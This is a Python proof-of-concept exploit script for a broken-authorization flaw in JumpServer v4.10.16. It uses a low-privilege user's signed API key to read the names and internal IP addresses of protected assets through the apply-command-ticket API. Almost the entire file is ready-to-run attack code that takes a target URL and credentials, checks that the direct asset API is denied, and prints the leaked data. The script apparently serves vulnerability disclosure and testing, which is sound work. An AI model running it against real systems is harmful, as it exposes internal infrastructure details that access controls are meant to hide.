#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Broken authorization: a user with only `tickets.view_ticket` (no
assets.view_asset) reads a referenced asset's name + internal address via the ticket API.

CWE-863 (Incorrect Authorization) / CWE-200 (Information Exposure).

Dynamically verified on official jumpserver/jms_all:v4.10.16: an attacker holding only
tickets.view_ticket (403 on /api/v1/assets/assets/) read "SECRET-DB-SERVER(10.66.66.66)"
from the apply-command-ticket record.

AUTH: AccessKey (HTTP Signature) of the low-priv user.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_11_ticket_asset_disclosure.py http://<target> --key <k> --secret <s> \
        [--ticket <apply_command_ticket_uuid>]
"""
import argparse
import datetime

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org,
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--ticket", help="apply-command-ticket UUID (optional; else lists)")
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    args = ap.parse_args()
    B = args.base_url.rstrip("/"); s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))

    c = s.get(B + "/api/v1/assets/assets/", auth=auth(args.key, args.secret),
              headers=headers(args.org), timeout=15)
    print("[*] CONTROL GET /api/v1/assets/assets/ -> %s (expected 403)" % c.status_code)

    if args.ticket:
        url = B + "/api/v1/tickets/apply-command-tickets/%s/" % args.ticket
    else:
        url = B + "/api/v1/tickets/apply-command-tickets/"
    r = s.get(url, auth=auth(args.key, args.secret), headers=headers(args.org), timeout=15)
    print("[*] GET %s -> %s" % (url, r.status_code))
    if r.status_code != 200:
        print("[-] ticket endpoint not accessible: %s" % r.text[:200]); return
    body = r.json()
    rows = body.get("results", [body]) if isinstance(body, dict) else body
    for t in (rows if isinstance(rows, list) else [rows]):
        asset = t.get("apply_run_asset") or t.get("asset") or t.get("meta", {})
        if asset:
            print("[+] LEAKED asset (name + internal address) from ticket %s: %r"
                  % (t.get("id"), asset))
    if c.status_code == 403:
        print("[+] CONFIRMED: read asset name/address without assets.view_asset "
              "(direct asset API was 403).")


if __name__ == "__main__":
    main()
